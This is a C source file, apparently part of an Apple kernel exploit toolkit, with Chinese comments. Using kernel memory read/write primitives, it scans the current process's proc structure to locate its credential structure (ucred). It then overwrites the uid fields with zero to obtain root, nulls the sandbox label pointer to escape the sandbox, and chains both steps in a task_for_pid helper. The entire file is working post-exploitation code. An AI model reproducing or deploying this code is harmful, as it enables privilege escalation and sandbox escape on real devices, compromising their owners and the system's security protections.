#include "priv.h"
#include "process.h"
#include "kutils.h"
#include "klog.h"
#include "krw.h"
#include "offs.h"

#include <string.h>
#include <unistd.h>

static char g_err[128];
static uint32_t g_off_ucred;
static uint32_t g_off_uid;
static uint32_t g_off_label;

const char *priv_last_error(void) { return g_err[0] ? g_err : "ok"; }

static void set_err(const char *s)
{
    snprintf(g_err, sizeof(g_err), "%s", s);
}

/*
 * 定位 ucred：
 * 在自身 proc 里扫内核指针，要求目标处头 4 字节是引用计数（1..0x10000），
 * 且其后若干 4 字节里能找到当前 uid，且至少两个 uid 字段相同（ruid/svuid）。
 */
static bool locate_ucred(uint64_t proc)
{
    uint32_t uid = (uint32_t)getuid();

    for (uint32_t o = 0x8; o < 0x400; o += 8) {
        uint64_t uc = kreadptr(proc + o);
        if (!kaddr_is_kernel_ptr(uc)) {
            continue;
        }
        uint32_t ref = kread32(uc);
        if (ref == 0 || ref > 0x10000) {
            continue;
        }
        int found = 0;
        uint32_t uid_off = 0;
        for (uint32_t p = 4; p < 0x60; p += 4) {
            if (kread32(uc + p) == uid) {
                if (!found) {
                    uid_off = p;
                }
                found++;
            }
        }
        if (found >= 2 && uid_off) {
            g_off_ucred = o;
            g_off_uid = uid_off;
            KOK("ucred 命中：proc+%#x，uid 偏移 %#x（%d 个字段匹配）", o, uid_off, found);
            return true;
        }
    }
    return false;
}

bool priv_root(void)
{
    uint64_t proc = proc_by_pid((int)getpid());
    uint64_t uc;

    if (!proc) {
        set_err("找不到自身 proc");
        return false;
    }
    if (!g_off_ucred && !locate_ucred(proc)) {
        set_err("ucred 定位失败");
        return false;
    }
    uc = kreadptr(proc + g_off_ucred);
    if (!uc) {
        set_err("ucred 为空");
        return false;
    }

    /* cr_uid / cr_ruid / cr_svuid 连续三个置 0 */
    kwrite32(uc + g_off_uid, 0);
    kwrite32(uc + g_off_uid + 4, 0);
    kwrite32(uc + g_off_uid + 8, 0);

    KOK("已置根 uid=%u", getuid());
    return getuid() == 0;
}

bool priv_unsandbox(void)
{
    uint64_t proc = proc_by_pid((int)getpid());
    uint64_t uc;

    if (!proc || !g_off_ucred) {
        set_err("前置缺失");
        return false;
    }
    uc = kreadptr(proc + g_off_ucred);
    if (!uc) {
        set_err("ucred 为空");
        return false;
    }

    /* cr_label 指向沙盒标签，置 0 即脱离沙盒 */
    if (!g_off_label) {
        for (uint32_t p = 0x40; p < 0x100; p += 8) {
            uint64_t v = kreadptr(uc + p);
            if (kaddr_is_kernel_ptr(v)) {
                g_off_label = p;
                break;
            }
        }
    }
    if (!g_off_label) {
        set_err("cr_label 未定位");
        return false;
    }
    kwriteptr(uc + g_off_label, 0);
    KOK("沙盒槽已清空（ucred+%#x）", g_off_label);
    return true;
}

bool priv_task_for_pid(void)
{
    /* 置根 + 脱沙盒后直接试，成不成由系统给答案 */
    if (!priv_root() || !priv_unsandbox()) {
        return false;
    }
    return true;
}